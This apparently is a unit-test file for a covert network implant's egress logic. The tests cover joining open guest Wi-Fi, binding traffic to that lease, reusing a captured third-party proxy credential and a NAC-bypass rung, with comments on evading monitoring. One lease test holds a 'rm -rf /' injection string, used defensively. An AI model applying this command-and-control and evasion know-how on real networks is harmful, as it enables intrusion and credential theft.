        # **And with the kernel's rule gone too**, which is the only
        # state in which the passed address is the *sole* source of it:
        # with a rule still installed the kernel's own reader finds the
        # address, so an argument dropped from the candidate set would
        # change nothing.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        os.unlink(os.path.join(beacon._way_out_state_dir,
                               "way_out_radio.lease"))
        self.kernel_rules[:] = []
        del ran[:]

        beacon.stop()

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip addr del 192.168.9.42/24 dev wlan0", joined,
                      "the address the rung was holding was left on the "
                      "radio once its lease file was gone: %r" % (joined,))

    def test_a_rollback_with_no_radio_left_drops_the_bind_and_says_so(self):
        # Rung 4 called this as `_radio_rollback(iface or "", ...)` while
        # `Beacon.stop()` guarded the identical call -- so with the radio
        # gone from sysfs between the association and rung 4, three
        # commands went out with no device at all, the release returned
        # early (no `dhclient -r`), and the answer still said every step
        # had been rolled back. Refused in the method, which is the
        # ruling it already made about the prefix: then no caller can get
        # it wrong.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        del ran[:]

        answer = beacon._radio_rollback("", "192.168.9.42", "the radio went")

        self.assertEqual([" ".join(argv) for argv in ran], [],
                         "commands went out with no device")
        self.assertIn("no wireless interface left", answer)
        self.assertEqual(beacon._way_out_source, "",
                         "the source bind outlived the rung, so every "
                         "socket still leaves by an address that is gone")

    def test_every_rollback_deletes_the_lease_at_its_own_prefix(self):
        # The prefix was a parameter of `_radio_rollback` with a default
        # of 24, and a caller added later forgot it -- so on a /22 guest
        # network the rollback ran `ip addr del <address>/24`, which the
        # kernel answers "Address not found" to, and left the address on
        # the interface after the sentence that says every step was
        # rolled back. The lease is the file this rung keeps for exactly
        # this question, so the rollback reads it itself and no caller
        # can get it wrong. **Every** path that rolls back, because the
        # one that forgot was the newest of four.
        slash22 = ("lease {\n  fixed-address 192.168.9.42;\n"
                   "  option subnet-mask 255.255.252.0;\n"
                   "  option routers 192.168.9.1;\n}\n")

        def deletes(ran):
            return [" ".join(argv) for argv in ran
                    if argv[:3] == ["ip", "addr", "del"]]

        with self.subTest(path="a step of the rung failing"):
            beacon = self.beacon(tap=self.open_ssid())
            self.onboard(beacon)
            ran = self.radio(beacon, fail_at="ip rule add", lease=slash22)
            beacon._exec_egress("radio")
            self.assertEqual(deletes(ran),
                             ["ip addr del 192.168.9.42/22 dev wlan0"])

        with self.subTest(path="rung 4 rolling it back first"):
            beacon = self.beacon(tap=self.open_ssid())
            self.onboard(beacon)
            ran = self.radio(beacon, lease=slash22)
            self.assertNotIn("[error]", beacon._exec_egress("radio"))
            del ran[:]
            beacon._exec_egress("identity")
            self.assertEqual(deletes(ran),
                             ["ip addr del 192.168.9.42/22 dev wlan0"])

        with self.subTest(path="the beacon stopping"):
            beacon = self.beacon(tap=self.open_ssid())
            self.onboard(beacon)
            ran = self.radio(beacon, lease=slash22)
            self.assertNotIn("[error]", beacon._exec_egress("radio"))
            del ran[:]
            beacon.stop()
            self.assertEqual(deletes(ran),
                             ["ip addr del 192.168.9.42/22 dev wlan0"])

    def test_the_release_makes_them_private_too(self):
        # The release is reached *before* the acquire when the interface
        # cannot be brought up or the association fails, and it creates
        # an empty lease file of its own -- 0644, measured. A chmod at
        # the acquire covered one of four call sites.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        lease = os.path.join(beacon._way_out_state_dir, "way_out_radio.lease")
        pid = self.pid_path
        for path in (lease, pid):
            with open(path, "w") as handle:
                handle.write("x")
            os.chmod(path, 0o644)

        beacon._radio_release("wlan0")

        for path in (lease, pid):
            with self.subTest(path=os.path.basename(path)):
                self.assertEqual(oct(os.stat(path).st_mode & 0o777),
                                 oct(0o600))

    def test_stopping_the_beacon_rolls_the_rung_back(self):
        # What makes this rung useful is `_way_out_source` -- a socket
        # bind held in memory, which dies with the process. What it
        # leaves behind does not: an association, a lease, a DHCP client,
        # an address and a scoped route. `raccoon-beacon.service` is
        # `Restart=always`, so a restart left an implant associated to a
        # guest network with nothing bound to it and a client renewing
        # there for the life of the device -- and the page's "until the
        # device is restarted or the rung is rolled back" calls a unit
        # restart neither.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertTrue(beacon._way_out_source, "the rung did not take")
        del ran[:]

        beacon.stop()

        joined = [" ".join(argv) for argv in ran]
        self.assertTrue(
            [c for c in joined if c.startswith("dhclient -r")],
            "the client was left renewing: %r" % (joined,))
        self.assertIn("ip route del default via 192.168.9.1 dev wlan0 table 100", joined)
        self.assertIn("ip addr del 192.168.9.42/24 dev wlan0", joined)
        self.assertIn("iw dev wlan0 disconnect", joined)
        self.assertEqual(beacon._way_out_source, "")

    def test_a_beacon_that_never_took_the_rung_rolls_nothing_back(self):
        # The other direction, so the teardown cannot become "always run
        # the rollback": a beacon that never associated has nothing to
        # undo, and `iw`/`dhclient` on an interface it never touched is
        # noise on the one channel an operator reads.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon)

        beacon.stop()

        self.assertEqual([" ".join(argv) for argv in ran], [])

    def test_the_rungs_own_dhclient_does_not_share_a_pid_file(self):
        # The two clients used dhclient's default `/var/run/dhclient.pid`
        # between them, and `dhclient -r` ends whatever that names: so
        # rung 4's teardown released *this* rung's client and left its
        # own, which leased the host's address back twenty seconds after
        # the teardown whose line says the bridge is transparent again.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon)
        beacon._exec_egress("radio")

        asked = [" ".join(argv) for argv in ran
                 if argv and argv[0] == "dhclient"]
        self.assertTrue(asked, "the rung never ran a client")
        for command in asked:
            with self.subTest(command=command):
                self.assertIn("-pf " + self.pid_path, command)

    def test_a_failure_to_associate_rolls_back_and_says_which_ssid(self):
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon, fail_at="iw dev wlan0 connect")
        answer = beacon._exec_egress("radio")
        self.assertIn("[error]", answer)
        self.assertIn("GuestWifi", answer)
        self.assertIn("ip link set wlan0 down", [" ".join(a) for a in ran])

    def test_a_lease_with_no_address_rolls_back(self):
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon, lease="lease {\n}\n")
        answer = beacon._exec_egress("radio")
        self.assertIn("[error]", answer)
        self.assertIn("lease", answer.lower())
        self.assertIn("ip link set wlan0 down", [" ".join(a) for a in ran])

    def test_a_lease_whose_values_are_not_addresses_rolls_back(self):
        # dhclient is the only writer today, but the lease lives in the
        # state directory this project hardens against a local attacker
        # who got there first -- and what is read from it goes into
        # `ip rule add from <x>` and `ip addr replace <x>/<n>`. Nothing
        # here runs a shell, so the cost is a confusing argv rather than
        # an injection; it is refused anyway, because "the lease is
        # incomplete" is a failure the rung already knows how to undo.
        for text in ("lease {\n  fixed-address not-an-address;\n"
                     "  option routers 10.0.0.1;\n}\n",
                     "lease {\n  fixed-address 10.77.0.5;\n"
                     "  option routers 999.1.1.1;\n}\n",
                     "lease {\n  fixed-address 10.77.0.5;\n"
                     "  option routers ; rm -rf /;\n}\n",
                     # Too few parts, too many, and an empty one.
                     "lease {\n  fixed-address 10.77;\n"
                     "  option routers 10.0.0.1;\n}\n",
                     "lease {\n  fixed-address 10.77.0.5.9;\n"
                     "  option routers 10.0.0.1;\n}\n",
                     "lease {\n  fixed-address 10..0.5;\n"
                     "  option routers 10.0.0.1;\n}\n",
                     # And a digit that is not an ASCII digit:
                     # `str.isdigit` answers True for these.
                     "lease {\n  fixed-address \uff11\uff10.0.0.5;\n"
                     "  option routers 10.0.0.1;\n}\n"):
            with self.subTest(lease=text.split("\n")[1].strip()):
                beacon = self.beacon(tap=self.open_ssid())
                self.onboard(beacon)
                ran = self.radio(beacon, lease=text)
                answer = beacon._exec_egress("radio")
                self.assertIn("[error]", answer)
                self.assertIn("lease", answer.lower())
                self.assertIn("ip link set wlan0 down",
                              [" ".join(a) for a in ran])

    def test_it_takes_the_ssid_it_is_given_when_that_one_is_open(self):
        beacon = self.beacon(tap={"ssids": [
            {"ssid": "GuestWifi", "open": True},
            {"ssid": "Visitors", "open": True}]})
        self.onboard(beacon)
        ran = self.radio(beacon)
        answer = beacon._exec_egress("radio Visitors")
        self.assertIn("Visitors", answer)
        self.assertTrue(any("connect Visitors" in " ".join(a) for a in ran))

    def test_the_scoped_route_is_one_this_implant_can_actually_use(self):
        # The sharp end of the rung, and it did not work: `ip rule from
        # <addr>` matches only packets whose *source* is that address, and
        # for a locally-generated connection the kernel looks the route up
        # with an unspecified source -- so table 100 was unreachable and
        # the implant's traffic kept leaving exactly where it did before,
        # while the verb reported success. Something has to bind it.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        answer = beacon._exec_egress("radio")

        self.assertNotIn("[error]", answer)
        self.assertEqual(beacon._way_out_source, "192.168.9.42")
        # And the sockets that carry this implant's traffic use it.
        session = beacon._proxy_session or beacon_mod._HttpSession()
        self.assertEqual(session.source_address, ("192.168.9.42", 0))
        self.assertIn("192.168.9.42", answer)

    def test_a_dns_query_leaves_from_the_same_address(self):
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        beacon._exec_egress("radio")

        bound = []

        class FakeSocket(object):
            def __init__(self, *_a, **_k):
                pass

            def settimeout(self, _seconds):
                pass

            def bind(self, address):
                bound.append(address)

            def sendto(self, *_a):
                pass

            def recvfrom(self, _size):
                # Twelve bytes of nothing: enough for `_dns_query` to
                # return an empty answer rather than raise, which keeps
                # this test about the bind and nothing else.
                return b"\x00" * 12, ("10.0.0.2", 53)

            def close(self):
                pass

        with mock.patch.object(beacon_mod.socket, "socket", FakeSocket):
            beacon_mod._dns_query("x.lan", "TXT", "10.0.0.2", timeout=1,
                                  source=beacon._way_out_source)
        self.assertEqual(bound, [("192.168.9.42", 0)])

    def test_the_source_survives_the_leg_that_the_radio_delivered(self):
        # This test used to assert the opposite, and it was asserting the
        # defect. A leg delivering is the moment the rung is *working* --
        # the delivery came through table 100 -- so unbinding there sent
        # the next cycle back out of the dead tapped port, with
        # `_stuck_cycles` reset to zero, so the implant had to re-climb
        # five hours to re-run the rung. One delivering cycle per five
        # hours, for ever: a rung that only looks like a way out, which is
        # the design's own anti-goal.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        beacon._exec_egress("radio")
        self.assertEqual(beacon._way_out_source, "192.168.9.42")

        beacon._leg_recovered()
        self.assertEqual(beacon._way_out_source, "192.168.9.42")
        self.assertEqual(beacon._proxy_session.source_address,
                         ("192.168.9.42", 0))

    def test_the_tapped_paths_proxy_does_not_come_onto_the_radio(self):
        # Rung 2 crosses at one hour dark and rung 3 at five, so "borrow
        # the host's proxy, then move onto the radio" is the ladder's
        # *ordinary* climb. The bind used to carry `proxies` and
        # `headers` across, so the implant went on posting to an RFC1918
        # address on the **tapped** network from the radio's address over
        # a table-100 route on which it does not exist: the reversible
        # rung poisoned the rung above it, nothing delivered, nothing
        # unbound, and the next step was the irreversible one. And on an
        # open guest SSID, which hands out the same private space, a
        # stranger answering at that address would be offered a third
        # party's `Proxy-Authorization`.
        beacon = self.beacon(tap=self.open_ssid(),
                             borrow={"credentials": [A_CREDENTIAL]})
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("credential"))
        self.assertTrue(beacon._proxy_session.proxies)
        self.assertIn("Proxy-Authorization", beacon._proxy_session.headers)

        beacon._exec_egress("radio")

        self.assertEqual(beacon._proxy_session.source_address,
                         ("192.168.9.42", 0))
        self.assertEqual(beacon._proxy_session.proxies, {})
        self.assertEqual(beacon._proxy_session.headers, {})
        self.assertFalse(beacon._proxy_session.trust_env,
                         "the environment's proxies are the host "
                         "network's too")

    def test_rung_four_rolls_the_radio_back_before_taking_the_identity(self):
        # Rung 3 crosses at hour 5 and rung 4 at hour 7, and the window
        # closes only when a leg **delivers** -- so "the radio associated
        # and still cannot reach the server" is the state the ladder is
        # designed to pass through, and the commonest outcome of a
        # corporate guest SSID. Rung 4's whole effect is on the tapped
        # port: `nac_bypass` rewrites what leaves `eth0` and `br0` under
        # the host's MAC. With the lease still bound, every socket is
        # pinned to the radio's address and `ip rule from <lease>` sends
        # it out `wlan0` -- the identity taken, the one-shot spent, and
        # not one byte using it. The irreversible rung wins.
        beacon = self.beacon(tap=self.open_ssid(),
                             borrow={"credentials": [A_CREDENTIAL]})
        self.onboard(beacon)
        # A /22, so the rollback's prefix is observable: every other
        # guess here would be /24.
        ran = self.radio(beacon, lease=(
            "lease {\n  fixed-address 192.168.9.42;\n"
            "  option subnet-mask 255.255.252.0;\n"
            "  option routers 192.168.9.1;\n}\n"))
        beacon._exec_egress("credential")
        proxies = dict(beacon._proxy_session.proxies)
        beacon._exec_egress("radio")
        self.assertEqual(beacon._way_out_source, "192.168.9.42")
        del ran[:]

        answer = beacon._exec_egress("identity")

        self.assertNotIn("[error]", answer)
        self.assertIn("was rolled back first", answer,
                      "the answer -- and so the trail's own record of the "
                      "one irreversible rung -- does not say the radio rung "
                      "went first: %r" % (answer,))
        self.assertEqual(beacon._way_out_source, "",
                         "the identity was taken with every socket still "
                         "pinned to the radio's lease")
        self.assertIsNone(beacon._proxy_session.source_address)
        # And the tapped path the implant is going back to.
        self.assertEqual(beacon._proxy_session.proxies, proxies)
        joined = [" ".join(command) for command in ran]
        self.assertIn("ip route del default via 192.168.9.1 dev wlan0 table 100", joined)
        self.assertIn("ip rule del from 192.168.9.42 table 100 pref 29999", joined)
        # The lease's own prefix, not the /24 every other guess makes:
        # `ip addr del <address>/24` fails on a /22 guest network and
        # leaves the address on the interface.
        self.assertIn("ip addr del 192.168.9.42/22 dev wlan0", joined)

    def test_rung_four_with_no_radio_says_nothing_about_a_rollback(self):
        beacon = self.beacon(tap=self.open_ssid())
        answer = beacon._exec_egress("identity")
        self.assertNotIn("[error]", answer)
        self.assertNotIn("rolled back", answer)

    def test_rung_four_names_what_the_teardown_actually_left(self):
        # `done` is False for four reasons and the literal was true of
        # one of them -- no radio in sysfs. For the other three (a route
        # the replay will not take back, a device that is gone, a table
        # it could not read) the radio is **empty**: no rule, no
        # address, no client. Measured. And the sentence this verb
        # wrote at the moment of the one irreversible move sent whoever
        # recovers the device looking for all three, in the answer and
        # on the trail; the comment beside it claimed it came from the
        # rollback's own answer while that answer was thrown away.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        # A record the replay will not take back, so the teardown
        # refuses while leaving nothing behind.
        record = beacon._radio_ledger()
        record["displaced"] = "default via 10.0.0.1 dev gone0"
        beacon._way_out_write("way_out_radio.route", record)
        beacon._radio_displaced = record["displaced"]
        self.radio(beacon)

        answer = beacon._exec_egress("identity")

        self.assertEqual(self.kernel_addresses, {},
                         "this test needs the radio to have come off "
                         "cleanly: %r" % (self.kernel_addresses,))
        self.assertEqual(self.kernel_rules, [])
        self.assertNotIn("an address, an association and a DHCP client",
                         answer,
                         "rung 4 named three artefacts that are not there, "
                         "at the one irreversible move: %r" % answer)
        self.assertIn("teardown did not finish", answer)
        self.assertIn("gone0", answer,
                      "the answer does not say what did not come off: %r"
                      % answer)

    def test_rung_four_does_not_claim_a_rollback_the_radio_refused(self):
        # The radio can go between rung 3 and rung 4 -- `_radio_iface`
        # reads sysfs, and an adapter that reset or a driver that
        # crashed leaves nothing to roll back. The rollback refuses, with
        # the bind dropped and a warning that says what may be left
        # behind; rung 4 appended "The radio rung was rolled back first"
        # on the strength of having *called* it. That sentence is the
        # verb's answer, and the verb's answer is the trail's `outcome`
        # verbatim -- so the one durable record of the one irreversible
        # rung carried a step nobody took.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon)
        beacon._exec_egress("radio")
        self.assertEqual(beacon._way_out_source, "192.168.9.42")
        del ran[:]

        with mock.patch.object(beacon, "_radio_iface",
                               lambda: (None, "no wireless interface")):
            answer = beacon._exec_egress("identity")

        self.assertNotIn("[error]", answer,
                         "the radio being gone does not refuse rung 4: the "
                         "tapped port is where this rung acts")
        self.assertNotIn("was rolled back first", answer)
        self.assertIn("could not be rolled back", answer)
        self.assertIn("may be left on the radio", answer)
        # The half that does happen, and is why the rung may go on: the
        # bind is this process's own and needs no device.
        self.assertEqual(beacon._way_out_source, "")
        self.assertIsNone(beacon._proxy_session.source_address)
        # And no command went out at a device that is not there.
        self.assertEqual([" ".join(argv) for argv in ran], [])

    def test_a_delivering_leg_drops_the_stashed_credential(self):
        # The bind survives a delivering leg on purpose, so the stash did
        # too -- and it holds a third party's `Proxy-Authorization`. A
        # rollback in a later outage would have put a weeks-old Basic
        # token back on the session and replayed it against the host's
        # proxy, which is how "an account that locks out" happens. The
        # two guards against a capture crossing outages are both about
        # the *file*, not about this copy in memory.
        beacon = self.beacon(tap=self.open_ssid(),
                             borrow={"credentials": [A_CREDENTIAL]})
        self.onboard(beacon)
        self.radio(beacon)
        beacon._exec_egress("credential")
        proxies = dict(beacon._proxy_session.proxies)
        self.assertTrue(proxies, "there was no borrowed proxy to keep")
        beacon._exec_egress("radio")
        self.assertIsNotNone(beacon._way_out_tapped_path)

        beacon._leg_recovered()

        self.assertEqual(beacon._way_out_source, "192.168.9.42",
                         "the bind is still meant to survive this")
        beacon._radio_rollback("wlan0", "192.168.9.42", "a later outage")
        # The credential is gone and the path is not. Dropping the whole
        # stash left the implant back on the tapped port with no proxy
        # and `trust_env` off -- `c2.proxy.mode: none` applied with
        # nobody asking, and on an NTLM build the relay's own loopback
        # URL gone with it.
        self.assertEqual(beacon._proxy_session.headers, {})
        self.assertEqual(beacon._proxy_session.proxies, proxies)
        self.assertTrue(beacon._proxy_session.trust_env)

    def test_a_rollback_puts_the_tapped_paths_proxy_back(self):
        # The rung leaves the implant as it found it: back on the tapped
        # port, the borrowed proxy was the right one, and an implant that
        # lost it to a failed radio attempt would have spent an attempt
        # of its budget for nothing.
        beacon = self.beacon(tap=self.open_ssid(),
                             borrow={"credentials": [A_CREDENTIAL]})
        self.onboard(beacon)
        self.radio(beacon)
        beacon._exec_egress("credential")
        proxies = dict(beacon._proxy_session.proxies)
        headers = dict(beacon._proxy_session.headers)

        beacon._exec_egress("radio")
        beacon._radio_rollback("wlan0", "192.168.9.42", "a test")

        self.assertEqual(beacon._proxy_session.proxies, proxies)
        self.assertEqual(beacon._proxy_session.headers, headers)
        self.assertIsNone(beacon._proxy_session.source_address)

    def test_every_tapped_network_verb_refuses_while_the_lease_holds(self):
        # Round six closed `credential` and `portal` inside
        # `_egress_borrow`; `proxy` and `rediscover` reached around it,
        # which is the same defect through the third door. `egress proxy`
        # put the host's RFC1918 proxy back on the radio-bound session
        # *and* turned `trust_env` back on, undoing both halves of what
        # the bind had done -- and the shipped example policy's second
        # rule is `when: {flags: [proxy_found]} / try: proxy`.
        beacon = self.beacon(tap=self.open_ssid(),
                             borrow={"credentials": [A_CREDENTIAL],
                                     "portal": A_PORTAL})
        self.onboard(beacon)
        self.radio(beacon)
        beacon._proxy.proxies.append({"url": "http://10.0.0.1:3128",
                                      "source": "env:http_proxy"})
        beacon._exec_egress("radio")

        for task in ("credential", "portal", "rediscover",
                     "proxy http://10.0.0.1:3128", "proxy 1"):
            with self.subTest(task=task):
                answer = beacon._exec_egress(task)
                self.assertIn("[error]", answer)
                self.assertIn("own radio", answer)
                self.assertEqual(beacon._proxy_session.proxies, {})
                self.assertEqual(beacon._proxy_session.headers, {})
                self.assertFalse(beacon._proxy_session.trust_env)
                self.assertEqual(beacon._proxy_session.source_address,
                                 ("192.168.9.42", 0))

    def test_the_gate_skips_them_so_no_budget_is_spent(self):
        # Refused by the arithmetic's own gate and not only inside each
        # verb, so the candidate walk moves on: a refusal the situation
        # guarantees must not cost an attempt the quieter rules below it
        # do not get.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        beacon._exec_egress("radio")

        for verb in ("proxy", "rediscover", "credential", "portal"):
            with self.subTest(verb=verb):
                allowed, numbers = beacon._way_out_allows(verb)
                self.assertFalse(allowed)
                self.assertEqual(numbers["blocked_by"],
                                 "the radio rung's lease")
        # And the carrier is deliberately not among them.
        self.assertTrue(beacon._way_out_allows("gsocket")[0])

    def test_the_borrow_verbs_refuse_while_the_radio_holds_a_lease(self):
        # Round five stopped the bind from *carrying* a borrowed proxy
        # onto the radio. This is the same defect from the other side:
        # nothing stopped a `credential` rule from putting one there
        # afterwards, and that is the ordinary climb -- rung 2 crosses at
        # hour 1, the window closes only when a leg **delivers**, so a
        # radio that associates and still cannot reach the team server
        # leaves the candidate walk running every cycle with rung 2 at
        # the top of it. The captured credential would then be offered to
        # whatever answers at an RFC1918 address on the guest network.
        beacon = self.beacon(tap=self.open_ssid(),
                             borrow={"credentials": [A_CREDENTIAL],
                                     "portal": A_PORTAL})
        self.onboard(beacon)
        self.radio(beacon)
        beacon._exec_egress("radio")

        for task in ("credential", "portal"):
            with self.subTest(task=task):
                answer = beacon._exec_egress(task)
                self.assertIn("[error]", answer)
                self.assertIn("own radio", answer)
                self.assertIn("192.168.9.42", answer)
        self.assertEqual(beacon._proxy_session.proxies, {})
        self.assertEqual(beacon._proxy_session.headers, {})

    def test_they_work_again_once_the_rung_is_rolled_back(self):
        beacon = self.beacon(tap=self.open_ssid(),
                             borrow={"credentials": [A_CREDENTIAL]})
        self.onboard(beacon)
        self.radio(beacon)
        beacon._exec_egress("radio")
        beacon._radio_rollback("wlan0", "192.168.9.42", "a test")

        self.assertNotIn("[error]", beacon._exec_egress("credential"))

    def test_a_second_radio_attempt_does_not_lose_the_stash(self):
        # Repeating the rung is the ordinary case -- no verb tests its own
        # result -- so the second attempt must not re-stash the empty
        # proxy it is already using and leave the rollback with nothing
        # to put back.
        beacon = self.beacon(tap=self.open_ssid(),
                             borrow={"credentials": [A_CREDENTIAL]})
        self.onboard(beacon)
        self.radio(beacon)
        beacon._exec_egress("credential")
        proxies = dict(beacon._proxy_session.proxies)

        beacon._exec_egress("radio")
        beacon._exec_egress("radio")
        # And the second bind leaves the radio's own session as bare as
        # the first did: nothing of the tapped path, and the
        # environment's proxies still off.
        self.assertEqual(beacon._proxy_session.proxies, {})
        self.assertEqual(beacon._proxy_session.headers, {})
        self.assertFalse(beacon._proxy_session.trust_env)

        beacon._radio_rollback("wlan0", "192.168.9.42", "a test")

        self.assertEqual(beacon._proxy_session.proxies, proxies)

    def test_a_rung_two_verb_does_not_quietly_unbind_the_radio(self):
        # Rung 2 crosses at one hour dark and rung 3 at five, so after
        # `radio` succeeds the candidate walk will reach `proxy` or
        # `credential` on a later cycle. Each of them builds a fresh
        # session, and each used to drop the bind while `_way_out_source`
        # went on claiming it -- so HTTP left by the dead tapped port with
        # the log line still saying "this implant's own traffic only".
        beacon = self.beacon(tap=self.open_ssid(),
                             borrow={"credentials": [A_CREDENTIAL]})
        self.onboard(beacon)
        self.radio(beacon)
        beacon._exec_egress("radio")

        beacon._proxy.proxies.append({"url": "http://10.0.0.9:3128"})
        for task in ("credential", "proxy http://10.0.0.9:3128",
                     "rediscover"):
            with self.subTest(task=task):
                beacon._exec_egress(task)
                self.assertEqual(beacon._proxy_session.source_address,
                                 ("192.168.9.42", 0), task)

    def test_a_rollback_drops_the_source_too(self):
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon, fail_at="ip rule add")
        self.assertIn("[error]", beacon._exec_egress("radio"))
        self.assertEqual(beacon._way_out_source, "")

    def test_a_failed_retry_unbinds_what_the_first_attempt_bound(self):
        # The only path on which the rollback's unbind is reachable, and
        # it is the ordinary one: the first attempt succeeded and bound
        # the lease, the second failed, and the association is gone -- so
        # sockets pinned to an address on a network the implant is no
        # longer associated with would be sockets that cannot reach
        # anything at all.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertEqual(beacon._way_out_source, "192.168.9.42")

        self.radio(beacon, fail_at="iw dev wlan0 connect")
        self.assertIn("[error]", beacon._exec_egress("radio"))
        self.assertEqual(beacon._way_out_source, "")
        self.assertIsNone(beacon._proxy_session.source_address)

    def test_a_second_attempt_does_not_tear_down_a_working_one(self):
        # No verb tests its own result, so the policy keeps choosing
        # `radio` on the next stuck cycle: a second attempt is the
        # ordinary case. It used to fail on `ip addr add` ("File exists"),
        # roll back with no address to go on -- so neither the table nor
        # the rule was removed -- and then disconnect and down the
        # interface, killing the association that was working.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        del ran[:]
        answer = beacon._exec_egress("radio")
        joined = [" ".join(argv) for argv in ran]
        self.assertNotIn("[error]", answer, joined)
        self.assertNotIn("iw dev wlan0 disconnect", joined,
                         "a second attempt tore down the first one's "
                         "association: %r" % joined)

    def test_a_rollback_clears_a_rule_this_attempt_did_not_install(self):
        # A rollback that only undid its own steps left the *previous*
        # attempt's source rule and table-100 route behind -- a change the
        # operator cannot see and cannot undo from the far side. The
        # **kernel's own rule table** is how a later rollback knows which
        # addresses to remove: this rung's table is nobody else's, so a
        # rule into it names an address this rung installed. The lease
        # file was tried for that question twice and is wrong both ways
        # -- it holds the newest block, and `dhclient` keeps only two.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        del ran[:]
        beacon._exec_egress("radio foo-not-open")      # declines, nothing ran
        ran2 = self.radio(beacon, fail_at="iw dev wlan0 connect")
        beacon._exec_egress("radio")
        joined = [" ".join(argv) for argv in ran2]
        self.assertIn("ip route del default via 192.168.9.1 dev wlan0 table 100", joined,
                      joined)
        self.assertIn("ip rule del from 192.168.9.42 table 100 pref 29999", joined,
                      joined)

    def test_the_lease_stays_in_the_private_directory(self):
        # Not litter: it is the only record of which address the source
        # rule was installed for that survives a restart of this process,
        # and it lives in the 0700 handoff directory with everything else.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertIn("way_out_radio.lease", os.listdir(self.state))

    def test_an_ssid_the_document_does_not_call_open_is_refused(self):
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        answer = beacon._exec_egress("radio CorpSecure")
        self.assertIn("[error]", answer)
        self.assertIn("CorpSecure", answer)


class TestTheDirectRetryWhenAProxyIsStale(RungCase):
    """A proxy that refuses the connection is a proxy to go around.

    `_https_post` has had a direct retry for a failing proxy since before
    this branch, but only behind `_ProxyError` -- and `_HttpSession.post`
    raises that only when urllib's reason string happens to contain
    "proxy" or "tunnel". A proxy that simply refused the connection,
    `[Errno 111] Connection refused`, arrived in the generic arm instead,
    so the one fallback written for exactly that case never ran.

    It matters on the ladder's ordinary climb: rung 2 borrows the host's
    proxy at hour 1, rung 3 moves this implant onto its own radio at hour
    5, and an RFC1918 proxy on the tapped network does not exist there.
    The bind no longer carries that proxy across -- see
    `TestTheRadioVerb` -- and this is the second net under it, for the
    case where the operator or the decider chose a proxy that has since
    stopped answering.
    """

    def a_beacon_posting_through(self, proxies, leased="192.168.9.42"):
        """A beacon whose every POST is refused, and what each one used."""
        beacon = self.beacon()
        beacon._registered = True
        beacon._way_out_source = leased
        # `_init_proxy` runs in `start()`, which these tests do not call.
        beacon._proxy_session = beacon._bound_session()
        beacon._proxy_session.proxies = dict(proxies)
        tried = []

        def post(self, url, json_data, headers, timeout=30):
            import urllib.error
            tried.append(dict(self.proxies))
            raise urllib.error.URLError(OSError(111, "Connection refused"))

        patcher = mock.patch.object(beacon_mod._HttpSession, "post", post)
        patcher.start()
        self.addCleanup(patcher.stop)
        return beacon, tried

    def test_a_refused_connection_through_a_proxy_is_retried_direct(self):
        beacon, tried = self.a_beacon_posting_through(
            {"https": "http://10.0.0.1:3128"})

        beacon._https_post("beacon", {"a": 1})

        self.assertEqual(len(tried), 2,
                         "the direct retry never ran, so a stale proxy "
                         "swallowed the check-in")
        self.assertTrue(tried[0], "the first attempt went direct")
        self.assertEqual(tried[1], {}, "the retry used the proxy again")

    def test_a_session_with_no_proxy_is_not_retried(self):
        # Nothing to go around: a retry here would be the same request
        # twice, which is a second round trip on a monitored network for
        # no new chance of delivery.
        beacon, tried = self.a_beacon_posting_through({})

        beacon._https_post("beacon", {"a": 1})

        self.assertEqual(len(tried), 1)

    def test_a_build_with_no_lease_is_not_retried_either(self):
        # The gate that keeps this out of every proxied build that never
        # enabled the way out: ungated, a proxy timeout on an ordinary
        # cycle produced a direct 443 to the team server on a proxy-only
        # network -- a blocked-egress log line to a known destination,
        # once per beacon interval, for ever.
        beacon, tried = self.a_beacon_posting_through(
            {"https": "http://10.0.0.1:3128"}, leased="")

        beacon._https_post("beacon", {"a": 1})

        self.assertEqual(len(tried), 1)

    def test_the_retry_keeps_the_radio_rungs_bind(self):
        import urllib.error
        beacon = self.beacon()
        beacon._registered = True
        beacon._proxy_session = beacon._bound_session()
        beacon._proxy_session.proxies = {"https": "http://10.0.0.1:3128"}
        beacon._way_out_source = "192.168.9.42"
        bound = []

        def post(self, url, json_data, headers, timeout=30):
            bound.append(self.source_address)
            raise urllib.error.URLError(OSError(111, "Connection refused"))

